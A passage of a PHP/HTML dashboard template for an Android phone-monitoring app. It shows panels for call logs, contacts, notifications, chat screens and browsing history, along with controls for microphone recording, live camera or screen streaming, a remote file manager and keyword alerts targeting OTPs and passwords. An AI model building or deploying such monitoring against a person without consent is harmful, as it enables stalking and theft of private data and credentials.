                                <option value="<?php echo $mv; ?>" <?php echo $callSyncMinutes === $mv ? 'selected' : ''; ?>><?php echo $ml; ?></option>
                            <?php endforeach; ?>
                        </select>
                        <button type="submit" class="trk-btn sm"><i class="fas fa-clock"></i> Save</button>
                    </form>
                    <form method="POST" style="display:inline;">
                        <input type="hidden" name="action" value="export_call_logs">
                        <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                        <button type="submit" class="trk-btn sm primary"><i class="fas fa-file-csv"></i> Export CSV</button>
                    </form>
                </div>
            </div>
            <div class="trk-table-wrap" style="max-height:420px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Name / Number</th><th>Type</th><th>Duration</th><th>Time</th></tr></thead>
                    <tbody id="trkCallBody"><?php echo trk_render_call_rows($snapshots['call_log'] ?? null); ?></tbody>
                </table>
            </div>
        </div>
        <div class="trk-snap-panel" data-snap-panel="contacts" style="display:none;">
            <div class="trk-table-wrap" style="max-height:420px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Name</th><th>Number</th><th>Type</th></tr></thead>
                    <tbody id="trkContactsBody"><?php echo trk_render_contacts_rows($snapshots['contacts'] ?? null); ?></tbody>
                </table>
            </div>
        </div>
        <div class="trk-snap-panel" data-snap-panel="calendar" style="display:none;">
            <div class="trk-table-wrap" style="max-height:420px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Event</th><th>Start</th><th>End</th><th>Location</th></tr></thead>
                    <tbody id="trkCalendarBody"><?php echo trk_render_calendar_rows($snapshots['calendar'] ?? null); ?></tbody>
                </table>
            </div>
        </div>
        <div class="trk-snap-panel" data-snap-panel="apps" style="display:none;">
            <div class="trk-table-wrap" style="max-height:420px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>App</th><th>Package</th><th>Foreground (24h)</th><th>Last Used</th><th>Type</th></tr></thead>
                    <tbody id="trkAppsBody"><?php echo trk_render_apps_rows($snapshots['apps'] ?? null); ?></tbody>
                </table>
            </div>
        </div>
        <div class="trk-snap-panel" data-snap-panel="notifications" style="display:none;">
            <div class="trk-table-wrap" style="max-height:420px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>App</th><th>Title</th><th>Message</th><th>Time</th></tr></thead>
                    <tbody id="trkNotifBody"><?php echo trk_render_notif_rows($snapshots['notifications'] ?? null); ?></tbody>
                </table>
            </div>
        </div>
        <div class="trk-snap-panel" data-snap-panel="chat_screen" style="display:none;">
            <div id="trkChatBody"><?php echo trk_render_chat_screen($snapshots['chat_screen'] ?? null); ?></div>
        </div>
        <div class="trk-snap-panel" data-snap-panel="site_web" style="display:none;">
            <div class="trk-table-wrap" style="max-height:420px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>URL</th><th>Page Title</th><th>Browser</th><th>Time</th></tr></thead>
                    <tbody id="trkWebBody"><?php echo trk_render_site_web_rows($snapshots['site_web'] ?? null); ?></tbody>
                </table>
            </div>
        </div>
    </div>

    <div class="trk-grid-2">
        <!-- Location history -->
        <div class="trk-card" id="trkLocHistoryCard">
            <h3><i class="fas fa-clock-rotate-left"></i> Location History</h3>
            <div class="trk-table-wrap" style="max-height:360px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Time</th><th>Coordinates</th><th>Accuracy</th><th>Provider</th></tr></thead>
                    <tbody id="trkLocationsBody">
                    <?php if (! $locations): ?>
                        <tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No location history yet.</td></tr>
                    <?php else: ?>
                        <?php foreach ($locations as $loc): ?>
                            <tr>
                                <td><?php echo htmlspecialchars(tracker_format_dt($loc['created_at'])); ?></td>
                                <td><a href="https://www.google.com/maps?q=<?php echo rawurlencode($loc['lat'] . ',' . $loc['lng']); ?>" target="_blank" rel="noopener" style="color:var(--primary-light); text-decoration:none;"><?php echo number_format((float) $loc['lat'], 5); ?>, <?php echo number_format((float) $loc['lng'], 5); ?></a></td>
                                <td><?php echo $loc['accuracy'] !== null ? round((float) $loc['accuracy']) . ' m' : '—'; ?></td>
                                <td><?php echo htmlspecialchars($loc['provider'] ?: '—'); ?></td>
                            </tr>
                        <?php endforeach; ?>
                    <?php endif; ?>
                    </tbody>
                </table>
            </div>
        </div>

        <!-- Action log -->
        <div class="trk-card">
            <h3><i class="fas fa-bolt"></i> Live Action Log</h3>
            <div class="trk-table-wrap" style="max-height:360px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Time</th><th>Action</th><th>Status</th><th>Result</th></tr></thead>
                    <tbody id="trkCommandsBody">
                    <?php if (! $commands): ?>
                        <tr><td colspan="4" class="trk-muted" style="text-align:center; padding:1.2rem;">No actions yet.</td></tr>
                    <?php else: ?>
                        <?php foreach ($commands as $c): ?>
                            <tr>
                                <td><?php echo htmlspecialchars(tracker_format_dt($c['created_at'])); ?></td>
                                <td><strong style="color:#fff;"><?php echo htmlspecialchars(tracker_command_label($c['command'])); ?></strong></td>
                                <td><span class="trk-badge <?php echo htmlspecialchars($c['status']); ?>"><?php echo htmlspecialchars(ucfirst($c['status'])); ?></span></td>
                                <td class="trk-result-cell"><?php echo htmlspecialchars($c['result'] ?: '—'); ?></td>
                            </tr>
                        <?php endforeach; ?>
                    <?php endif; ?>
                    </tbody>
                </table>
            </div>
        </div>
    </div>

    <!-- Schedule Restriction & SMS Commands -->
    <div class="trk-grid-2">
        <div class="trk-card" id="trkAnalyticsCard">
            <h3><i class="fas fa-chart-area"></i> Battery, Storage &amp; Network Analytics</h3>
            <div style="display:grid; grid-template-columns:repeat(auto-fit, minmax(150px, 1fr)); gap:0.6rem; margin-bottom:0.85rem;">
                <div class="trk-info-item"><div class="k">Battery</div><div class="v" id="anaBattery">—</div></div>
                <div class="trk-info-item"><div class="k">Storage Used</div><div class="v" id="anaStorage">—</div></div>
                <div class="trk-info-item"><div class="k">Network</div><div class="v" id="anaNetwork">—</div></div>
                <div class="trk-info-item"><div class="k">Last IP</div><div class="v" id="anaIp" style="font-family:monospace; font-size:0.78rem;">—</div></div>
            </div>
            <div style="margin-bottom:0.75rem;">
                <div class="trk-muted" style="font-size:0.75rem; margin-bottom:0.35rem;">Battery Level History (last 48 heartbeats)</div>
                <div id="anaBatteryBars" style="display:flex; align-items:flex-end; gap:3px; height:58px; padding:6px; border-radius:8px; background:rgba(15,23,42,0.7); border:1px solid rgba(148,163,184,0.15);"></div>
            </div>
            <div class="trk-table-wrap" style="max-height:190px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Time</th><th>Battery</th><th>Network</th><th>IP</th><th>Storage</th></tr></thead>
                    <tbody id="anaHistoryBody">
                        <tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1rem;">Waiting for heartbeat telemetry...</td></tr>
                    </tbody>
                </table>
            </div>
        </div>

        <div class="trk-card" id="trkAudioCard">
            <h3><i class="fas fa-microphone"></i> Audio Recording</h3>
            <p class="trk-muted" style="font-size:0.78rem; margin:0 0 0.7rem;">Records an audio clip (.m4a) using the device microphone when Microphone permission is granted. Clips appear below once uploaded.</p>
            <div style="display:flex; flex-wrap:wrap; gap:0.5rem; align-items:center; margin-bottom:0.75rem;">
                <select id="audioDurSel" class="trk-input" style="width:auto; padding:4px 8px; font-size:0.78rem;">
                    <option value="10">10 seconds</option>
                    <option value="15" selected>15 seconds</option>
                    <option value="30">30 seconds</option>
                    <option value="60">60 seconds</option>
                </select>
                <button type="button" class="trk-btn primary sm" id="audioRecBtn"><i class="fas fa-circle-dot"></i> Record Audio</button>
            </div>
            <div id="trkAudioList" style="display:grid; gap:0.55rem;">
                <div class="trk-muted" style="font-size:0.78rem;">No audio recordings yet.</div>
            </div>
        </div>

        <div class="trk-card" id="trkWebRtcCard">
            <h3><i class="fas fa-tower-broadcast"></i> WebRTC Live Stream (Low-Latency)
                <span id="rtcStatusBadge" class="trk-badge offline" style="margin-left:auto;">Idle</span>
            </h3>
            <p class="trk-muted" style="font-size:0.78rem; margin:0 0 0.7rem;">Uses peer-to-peer WebRTC signaling via this server (STUN: Google). Works with the v1.5.0+ APK for Front/Back Camera and Audio Only (screen capture uses Live Screen Auto unless MediaProjection consent is active).</p>
            <div style="display:flex; flex-wrap:wrap; gap:0.5rem; align-items:center; margin-bottom:0.65rem;">
                <select id="rtcSourceSel" class="trk-input" style="width:auto; padding:4px 8px; font-size:0.78rem;">
                    <option value="screen">Live Screen</option>
                    <option value="camera_front">Front Camera</option>
                    <option value="camera_back">Back Camera</option>
                    <option value="audio">Audio Only</option>
                </select>
                <button type="button" class="trk-btn primary sm" id="rtcStartBtn"><i class="fas fa-play"></i> Start WebRTC</button>
                <button type="button" class="trk-btn danger sm" id="rtcStopBtn" disabled><i class="fas fa-stop"></i> Stop</button>
                <button type="button" class="trk-btn sm" id="rtcFullBtn" style="margin-left:auto;"><i class="fas fa-expand"></i> Fullscreen</button>
            </div>
            <div style="background:#020617; border:1px solid rgba(148,163,184,0.2); border-radius:10px; overflow:hidden; min-height:220px; display:flex; align-items:center; justify-content:center;">
                <video id="rtcVideo" autoplay playsinline controls style="width:100%; max-height:420px; display:block; background:#020617;"></video>
            </div>
        </div>

        <div class="trk-card" id="trkFileManagerCard" style="grid-column: 1 / -1;">
            <h3><i class="fas fa-folder-tree"></i> File Manager
                <div style="margin-left:auto; display:inline-flex; gap:0.35rem;">
                    <button type="button" class="trk-btn sm primary" id="fmTabFoldersBtn"><i class="fas fa-folder-tree"></i> Folders</button>
                    <button type="button" class="trk-btn sm" id="fmTabMediaBtn"><i class="fas fa-photo-film"></i> Media Files <span id="snapCountFiles"></span></button>
                </div>
            </h3>
            <div id="fmFoldersPane">
                <div style="display:flex; flex-wrap:wrap; gap:0.45rem; align-items:center; margin-bottom:0.65rem;">
                    <button type="button" class="trk-btn sm" id="fmHomeBtn" title="Storage Root"><i class="fas fa-house"></i></button>
                    <button type="button" class="trk-btn sm" id="fmUpBtn" title="Parent Folder"><i class="fas fa-arrow-up"></i></button>
                    <input type="text" id="fmPathInput" class="trk-input" style="flex:1; min-width:200px; font-family:monospace; font-size:0.78rem;" value="/storage/emulated/0" placeholder="/storage/emulated/0">
                    <button type="button" class="trk-btn sm primary" id="fmOpenBtn"><i class="fas fa-folder-open"></i> Open</button>
                    <button type="button" class="trk-btn sm" id="fmNewFolderBtn"><i class="fas fa-folder-plus"></i> New Folder</button>
                    <button type="button" class="trk-btn sm" id="fmNewFileBtn"><i class="fas fa-file-circle-plus"></i> New File</button>
                </div>
                <div id="fmAccessWarn" style="display:none; margin-bottom:0.65rem; padding:0.55rem 0.75rem; border-radius:8px; background:rgba(245,158,11,0.14); border:1px solid rgba(245,158,11,0.35); color:#fde68a; font-size:0.78rem;"></div>
                <div class="trk-table-wrap" style="max-height:380px; overflow-y:auto;">
                    <table class="trk-table">
                        <thead><tr><th>Name</th><th>Type</th><th>Size</th><th>Modified</th><th style="text-align:right;">Actions</th></tr></thead>
                        <tbody id="fmEntriesBody">
                            <tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1.2rem;">Click <strong>Open</strong> to browse device folders.</td></tr>
                        </tbody>
                    </table>
                </div>
                <div id="fmEditorWrap" style="display:none; margin-top:0.85rem; padding:0.85rem; border-radius:10px; background:rgba(15,23,42,0.85); border:1px solid rgba(99,102,241,0.4);">
                    <div style="display:flex; align-items:center; justify-content:space-between; gap:0.5rem; margin-bottom:0.55rem; flex-wrap:wrap;">
                        <div style="font-size:0.82rem; font-weight:600; color:#e2e8f0;"><i class="fas fa-file-pen"></i> <span id="fmEditorTitle">Edit File</span></div>
                        <button type="button" class="trk-btn sm" id="fmEditorCloseBtn"><i class="fas fa-xmark"></i> Close</button>
                    </div>
                    <input type="text" id="fmEditorPath" class="trk-input" style="font-family:monospace; font-size:0.76rem; margin-bottom:0.5rem;" placeholder="/storage/emulated/0/example.txt">
                    <textarea id="fmEditorContent" class="trk-input" rows="8" style="font-family:monospace; font-size:0.78rem; line-height:1.45;" placeholder="File content (UTF-8 text)..."></textarea>
                    <div style="display:flex; justify-content:flex-end; gap:0.5rem; margin-top:0.55rem;">
                        <button type="button" class="trk-btn primary" id="fmEditorSaveBtn"><i class="fas fa-floppy-disk"></i> Save to Device</button>
                    </div>
                </div>
            </div>
            <div id="fmMediaPane" style="display:none;">
                <div style="display:flex; justify-content:space-between; align-items:center; gap:0.5rem; margin-bottom:0.65rem; flex-wrap:wrap;">
                    <span class="trk-muted" style="font-size:0.78rem;">MediaStore indexed files on the device.</span>
                    <button type="button" class="trk-btn sm primary" id="fmSyncMediaBtn"><i class="fas fa-rotate"></i> Sync Media Files</button>
                </div>
                <div class="trk-table-wrap" style="max-height:380px; overflow-y:auto;">
                    <table class="trk-table">
                        <thead><tr><th>Name</th><th>Path</th><th>Size</th><th>Modified</th><th style="text-align:right;">Actions</th></tr></thead>
                        <tbody id="trkFilesBody"><?php echo trk_render_files_rows($snapshots['files'] ?? null); ?></tbody>
                    </table>
                </div>
            </div>
        </div>

        <div class="trk-card" id="trkAlertsCard">
            <h3><i class="fas fa-bell"></i> SIM Change &amp; Keyword Alerts</h3>
            <p class="trk-muted" style="font-size:0.78rem; margin:0 0 0.75rem;">Current SIM: <strong style="color:#e2e8f0;"><?php echo htmlspecialchars($lastSim !== '' ? $lastSim : 'Waiting for device heartbeat'); ?></strong>. Alerts are logged in the Activity Log when a SIM changes or watched keywords appear in SMS, notifications, chats, browser history, or clipboard.</p>
            <form method="POST" style="display:grid; gap:0.65rem;">
                <input type="hidden" name="action" value="save_alert_config">
                <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                <label style="display:inline-flex; align-items:center; gap:6px; font-size:0.82rem; color:#e2e8f0; cursor:pointer;">
                    <input type="checkbox" name="sim_alert_enabled" value="1" <?php echo ! empty($alertCfg['sim_alert_enabled']) ? 'checked' : ''; ?>> Alert on SIM card change
                </label>
                <textarea name="alert_keywords" class="trk-input" rows="2" placeholder="Watched keywords (comma or new line separated), e.g. otp, bank, password, secret"><?php echo htmlspecialchars(implode(', ', (array) ($alertCfg['keywords'] ?? []))); ?></textarea>
                <div>
                    <button type="submit" class="trk-btn primary"><i class="fas fa-floppy-disk"></i> Save Alerts</button>
                </div>
            </form>
        </div>

        <div class="trk-card" id="trkAppRulesCard">
            <h3><i class="fas fa-ban"></i> App Blocking &amp; Screen-Time Limit</h3>
            <p class="trk-muted" style="font-size:0.78rem; margin:0 0 0.75rem;">Requires Accessibility (Live Control) on the phone. Daily screen-time limit also requires Usage Access. Rules sync automatically on heartbeat.</p>
            <form method="POST" style="display:grid; gap:0.65rem;">
                <input type="hidden" name="action" value="save_app_rules">
                <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                <div style="display:flex; flex-wrap:wrap; gap:0.75rem; align-items:center;">
                    <label style="display:inline-flex; align-items:center; gap:6px; font-size:0.82rem; color:#e2e8f0; cursor:pointer;">
                        <input type="checkbox" name="app_rules_enabled" value="1" <?php echo ! empty($appRules['enabled']) ? 'checked' : ''; ?>> Enable App Blocking / Limits
                    </label>
                    <label class="trk-muted" style="font-size:0.78rem; display:inline-flex; align-items:center; gap:6px;">Daily Limit (min, 0 = off)
                        <input type="number" name="daily_limit_minutes" class="trk-input" min="0" max="1440" style="width:90px; padding:4px 8px;" value="<?php echo (int) ($appRules['daily_limit_minutes'] ?? 0); ?>">
                    </label>
                    <label class="trk-muted" style="font-size:0.78rem; display:inline-flex; align-items:center; gap:6px;">On Limit
                        <select name="limit_action" class="trk-input" style="width:auto; padding:4px 8px;">
                            <option value="home" <?php echo ($appRules['limit_action'] ?? 'home') === 'home' ? 'selected' : ''; ?>>Return Home</option>
                            <option value="lock" <?php echo ($appRules['limit_action'] ?? 'home') === 'lock' ? 'selected' : ''; ?>>Lock Screen</option>
                        </select>
                    </label>
                </div>
                <textarea name="blocked_packages" id="trkBlockedPkgsInput" class="trk-input" rows="2" placeholder="Blocked package names (comma or new line separated), e.g. com.instagram.android, com.zhiliaoapp.musically"><?php echo htmlspecialchars(implode(', ', (array) ($appRules['blocked_packages'] ?? []))); ?></textarea>
                <div style="display:flex; flex-wrap:wrap; gap:0.4rem; align-items:center;">
                    <span class="trk-muted" style="font-size:0.74rem;">Quick add:</span>
                    <?php foreach (['YouTube'=>'com.google.android.youtube','TikTok'=>'com.zhiliaoapp.musically','Instagram'=>'com.instagram.android','Facebook'=>'com.facebook.katana','Snapchat'=>'com.snapchat.android'] as $pLabel => $pPkg): ?>
                        <button type="button" class="trk-btn sm" onclick="var el=document.getElementById('trkBlockedPkgsInput'); if(el && el.value.indexOf('<?php echo $pPkg; ?>')===-1){ el.value=(el.value.trim()?el.value.trim()+', ':'')+'<?php echo $pPkg; ?>'; }">+ <?php echo $pLabel; ?></button>
                    <?php endforeach; ?>
                    <button type="submit" class="trk-btn primary" style="margin-left:auto;"><i class="fas fa-floppy-disk"></i> Save Rules</button>
                </div>
            </form>
        </div>

        <div class="trk-card" id="trkLostModeCard">
            <h3><i class="fas fa-bullhorn"></i> Lost Mode Message &amp; Speak (TTS)</h3>
            <div style="display:grid; grid-template-columns:repeat(auto-fit, minmax(260px, 1fr)); gap:1rem;">
                <form method="POST" style="display:grid; gap:0.6rem;">
                    <input type="hidden" name="action" value="send_lost_message">
                    <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                    <div style="font-size:0.8rem; font-weight:600; color:#e2e8f0;"><i class="fas fa-mobile-screen-button"></i> Lock Screen / Alert Message</div>
                    <div style="display:grid; grid-template-columns:1fr 1fr; gap:0.5rem;">
                        <input type="text" name="lost_title" class="trk-input" value="Lost Phone Notice" placeholder="Title">
                        <input type="text" name="lost_phone" class="trk-input" placeholder="Contact phone (optional)">
                    </div>
                    <textarea name="lost_message" class="trk-input" rows="2" placeholder="This phone is lost. Please call the owner to return it."></textarea>
                    <div style="display:flex; align-items:center; justify-content:space-between; gap:0.5rem; flex-wrap:wrap;">
                        <label style="display:inline-flex; align-items:center; gap:5px; font-size:0.78rem; color:#cbd5e1; cursor:pointer;">
                            <input type="checkbox" name="lost_lock" value="1" checked> Lock screen too
                        </label>
                        <button type="submit" class="trk-btn primary"><i class="fas fa-paper-plane"></i> Send Lost Mode</button>
                    </div>
                </form>
                <form method="POST" style="display:grid; gap:0.6rem;">
                    <input type="hidden" name="action" value="send_tts">
                    <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                    <div style="font-size:0.8rem; font-weight:600; color:#e2e8f0;"><i class="fas fa-volume-high"></i> Speak Text Aloud (TTS)</div>
                    <textarea name="tts_text" class="trk-input" rows="3" required placeholder="Type a message for the phone to speak aloud..."></textarea>
                    <div style="display:flex; align-items:center; justify-content:space-between; gap:0.5rem; flex-wrap:wrap;">
                        <label style="display:inline-flex; align-items:center; gap:5px; font-size:0.78rem; color:#cbd5e1; cursor:pointer;">
                            <input type="checkbox" name="tts_max_vol" value="1" checked> Max volume
                        </label>
                        <button type="submit" class="trk-btn primary"><i class="fas fa-play"></i> Speak Now</button>
                    </div>
                </form>
            </div>
        </div>

        <div class="trk-card" id="trkGeofenceCard">
            <h3><i class="fas fa-draw-polygon"></i> Geofencing (Safe / Danger Zones)
                <button type="button" class="trk-btn sm" id="geoUseCurrentBtn" style="margin-left:auto;"><i class="fas fa-crosshairs"></i> Use Current Location</button>
            </h3>
            <p class="trk-muted" style="font-size:0.78rem; margin:0 0 0.75rem;">Click anywhere on the Live Location map above to fill coordinates automatically. Alerts appear in Activity Log when the device enters or exits a zone.</p>
            <form method="POST" style="margin-bottom:1rem; display:grid; gap:0.65rem;">
                <input type="hidden" name="action" value="add_geofence">
                <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                <div style="display:grid; grid-template-columns:1.5fr 1fr 1fr; gap:0.6rem;">
                    <input type="text" name="label" class="trk-input" required placeholder="Zone name (e.g. Home, Office)">
                    <select name="zone_type" class="trk-input">
                        <option value="safe">Safe Zone</option>
                        <option value="danger">Danger Zone</option>
                    </select>
                    <select name="geo_action" class="trk-input">
                        <option value="none">Alert Only</option>
                        <option value="lock">Lock Screen</option>
                        <option value="ring">Ring Alarm</option>
                        <option value="vibrate">Vibrate</option>
                    </select>
                </div>
                <div style="display:grid; grid-template-columns:1fr 1fr 1fr; gap:0.6rem;">
                    <input type="number" step="any" name="lat" id="geoLatInput" class="trk-input" required placeholder="Latitude" value="<?php echo $devicePub['last_lat'] !== null ? htmlspecialchars((string) $devicePub['last_lat']) : ''; ?>">
                    <input type="number" step="any" name="lng" id="geoLngInput" class="trk-input" required placeholder="Longitude" value="<?php echo $devicePub['last_lng'] !== null ? htmlspecialchars((string) $devicePub['last_lng']) : ''; ?>">
                    <input type="number" name="radius_m" class="trk-input" min="25" max="50000" value="200" required placeholder="Radius (m)">
                </div>
                <div style="display:flex; flex-wrap:wrap; gap:0.6rem; align-items:center; font-size:0.78rem; color:#cbd5e1;">
                    <label style="display:inline-flex; align-items:center; gap:5px; cursor:pointer;"><input type="checkbox" name="alert_on_enter" value="1" checked> Alert on Enter</label>
                    <label style="display:inline-flex; align-items:center; gap:5px; cursor:pointer;"><input type="checkbox" name="alert_on_exit" value="1" checked> Alert on Exit</label>
                    <button type="submit" class="trk-btn primary" style="margin-left:auto;"><i class="fas fa-plus"></i> Add Zone</button>
                </div>
            </form>
            <div class="trk-table-wrap" style="max-height:260px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Zone</th><th>Center / Radius</th><th>Triggers</th><th>State</th><th></th></tr></thead>
                    <tbody id="trkGeofencesBody">
                    <?php if (! $geofences): ?>
                        <tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1rem;">No geofence zones yet.</td></tr>
                    <?php else: ?>
                        <?php foreach ($geofences as $gf): ?>
                            <?php
                            $gfType = strtolower((string) ($gf['zone_type'] ?? 'safe'));
                            $gfTriggers = [];
                            if (! empty($gf['alert_on_enter'])) $gfTriggers[] = 'Enter';
                            if (! empty($gf['alert_on_exit'])) $gfTriggers[] = 'Exit';
                            $gfState = (string) ($gf['last_state'] ?? '');
                            $gfStateBadge = $gfState === 'inside' ? 'online' : ($gfState === 'outside' ? 'offline' : 'neutral');
                            ?>
                            <tr>
                                <td>
                                    <strong style="color:#fff;"><?php echo htmlspecialchars((string) $gf['label']); ?></strong>
                                    <div class="trk-sub"><span class="trk-badge <?php echo $gfType === 'danger' ? 'danger' : 'completed'; ?>"><?php echo strtoupper($gfType); ?></span><?php if (! empty($gf['action']) && $gf['action'] !== 'none'): ?> · <?php echo strtoupper(htmlspecialchars((string) $gf['action'])); ?><?php endif; ?></div>
                                </td>
                                <td><?php echo number_format((float) $gf['lat'], 5); ?>, <?php echo number_format((float) $gf['lng'], 5); ?><div class="trk-sub">Radius: <?php echo (int) $gf['radius_m']; ?>m</div></td>
                                <td><?php echo htmlspecialchars(implode(' / ', $gfTriggers) ?: '—'); ?></td>
                                <td><span class="trk-badge <?php echo ! empty($gf['enabled']) ? $gfStateBadge : 'neutral'; ?>"><?php echo ! empty($gf['enabled']) ? ($gfState !== '' ? ucfirst($gfState) : 'Waiting') : 'Paused'; ?></span></td>
                                <td style="white-space:nowrap; text-align:right;">
                                    <form method="POST" style="display:inline;">
                                        <input type="hidden" name="action" value="toggle_geofence">
                                        <input type="hidden" name="geofence_id" value="<?php echo (int) $gf['id']; ?>">
                                        <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                                        <button type="submit" class="trk-btn" style="padding:4px 8px; font-size:0.72rem;"><?php echo ! empty($gf['enabled']) ? 'Pause' : 'Enable'; ?></button>
                                    </form>
                                    <form method="POST" style="display:inline;" onsubmit="return confirm('Delete this geofence zone?');">
                                        <input type="hidden" name="action" value="delete_geofence">
                                        <input type="hidden" name="geofence_id" value="<?php echo (int) $gf['id']; ?>">
                                        <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                                        <button type="submit" class="trk-btn danger" style="padding:4px 8px; font-size:0.72rem;"><i class="fas fa-trash"></i></button>
                                    </form>
                                </td>
                            </tr>
                        <?php endforeach; ?>
                    <?php endif; ?>
                    </tbody>
                </table>
            </div>
        </div>

        <div class="trk-card" id="trkScheduleCard">
            <h3><i class="fas fa-calendar-check"></i> Schedule Restriction</h3>
            <form method="POST" style="margin-bottom:1rem; display:grid; gap:0.65rem;">
                <input type="hidden" name="action" value="add_schedule">
                <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                <div style="display:grid; grid-template-columns:1.5fr 1fr; gap:0.6rem;">
                    <input type="text" name="label" class="trk-input" required placeholder="Rule name (e.g. Night Lock)">
                    <select name="sched_action" class="trk-input">
                        <option value="lock">Lock Screen</option>
                        <option value="ring">Ring Alarm</option>
                        <option value="vibrate">Vibrate</option>
                    </select>
                </div>
                <div style="display:grid; grid-template-columns:1fr 1fr; gap:0.6rem;">
                    <label class="trk-muted" style="font-size:0.75rem;">Start Time
                        <input type="time" name="start_time" class="trk-input" value="22:00" required>
                    </label>
                    <label class="trk-muted" style="font-size:0.75rem;">End Time
                        <input type="time" name="end_time" class="trk-input" value="06:00" required>
                    </label>
                </div>
                <div style="display:flex; flex-wrap:wrap; gap:0.45rem; font-size:0.76rem; color:#cbd5e1;">
                    <?php foreach (['1'=>'Mon','2'=>'Tue','3'=>'Wed','4'=>'Thu','5'=>'Fri','6'=>'Sat','7'=>'Sun'] as $dk => $dl): ?>
                        <label style="display:inline-flex; align-items:center; gap:4px; background:rgba(148,163,184,0.08); padding:4px 8px; border-radius:6px; cursor:pointer;">
                            <input type="checkbox" name="days[]" value="<?php echo $dk; ?>" checked> <?php echo $dl; ?>
                        </label>
                    <?php endforeach; ?>
                </div>
                <div>
                    <button type="submit" class="trk-btn primary"><i class="fas fa-plus"></i> Add Schedule</button>
                </div>
            </form>
            <div class="trk-table-wrap" style="max-height:260px; overflow-y:auto;">
                <table class="trk-table">
                    <thead><tr><th>Rule</th><th>Window</th><th>Action</th><th>Status</th><th></th></tr></thead>
                    <tbody>
                    <?php if (! $schedules): ?>
                        <tr><td colspan="5" class="trk-muted" style="text-align:center; padding:1rem;">No schedule rules yet.</td></tr>
                    <?php else: ?>
                        <?php $dayLabels = ['1'=>'M','2'=>'T','3'=>'W','4'=>'T','5'=>'F','6'=>'S','7'=>'S']; ?>
                        <?php foreach ($schedules as $sc): ?>
                            <?php $dOut = implode(' ', array_map(static fn ($d) => $dayLabels[trim($d)] ?? $d, array_filter(explode(',', (string) $sc['days'])))); ?>
                            <tr>
                                <td><strong style="color:#fff;"><?php echo htmlspecialchars((string) $sc['label']); ?></strong><div class="trk-sub"><?php echo htmlspecialchars($dOut); ?></div></td>
                                <td><?php echo htmlspecialchars((string) $sc['start_time']); ?> – <?php echo htmlspecialchars((string) $sc['end_time']); ?></td>
                                <td><span class="trk-badge sent"><?php echo htmlspecialchars(strtoupper((string) $sc['action'])); ?></span></td>
                                <td><span class="trk-badge <?php echo ! empty($sc['enabled']) ? 'completed' : 'neutral'; ?>"><?php echo ! empty($sc['enabled']) ? 'Active' : 'Paused'; ?></span></td>
                                <td style="white-space:nowrap; text-align:right;">
                                    <form method="POST" style="display:inline;">
                                        <input type="hidden" name="action" value="toggle_schedule">
                                        <input type="hidden" name="schedule_id" value="<?php echo (int) $sc['id']; ?>">
                                        <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                                        <button type="submit" class="trk-btn" style="padding:4px 8px; font-size:0.72rem;"><?php echo ! empty($sc['enabled']) ? 'Pause' : 'Enable'; ?></button>
                                    </form>
                                    <form method="POST" style="display:inline;" onsubmit="return confirm('Delete this schedule?');">
                                        <input type="hidden" name="action" value="delete_schedule">
                                        <input type="hidden" name="schedule_id" value="<?php echo (int) $sc['id']; ?>">
                                        <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                                        <button type="submit" class="trk-btn danger" style="padding:4px 8px; font-size:0.72rem;"><i class="fas fa-trash"></i></button>
                                    </form>
                                </td>
                            </tr>
                        <?php endforeach; ?>
                    <?php endif; ?>
                    </tbody>
                </table>
            </div>
        </div>

        <div class="trk-card" id="trkSmsCmdCard">
            <h3><i class="fas fa-paper-plane"></i> SMS Commands</h3>
            <form method="POST" style="display:grid; gap:0.65rem; margin-bottom:1rem;">
                <input type="hidden" name="action" value="save_sms_cmds">
                <input type="hidden" name="csrf_test_name" value="<?php echo htmlspecialchars(function_exists('csrf_hash') ? csrf_hash() : ($_COOKIE['csrf_cookie_name'] ?? '')); ?>">
                <div style="display:flex; gap:1rem; flex-wrap:wrap; font-size:0.8rem; color:#cbd5e1;">
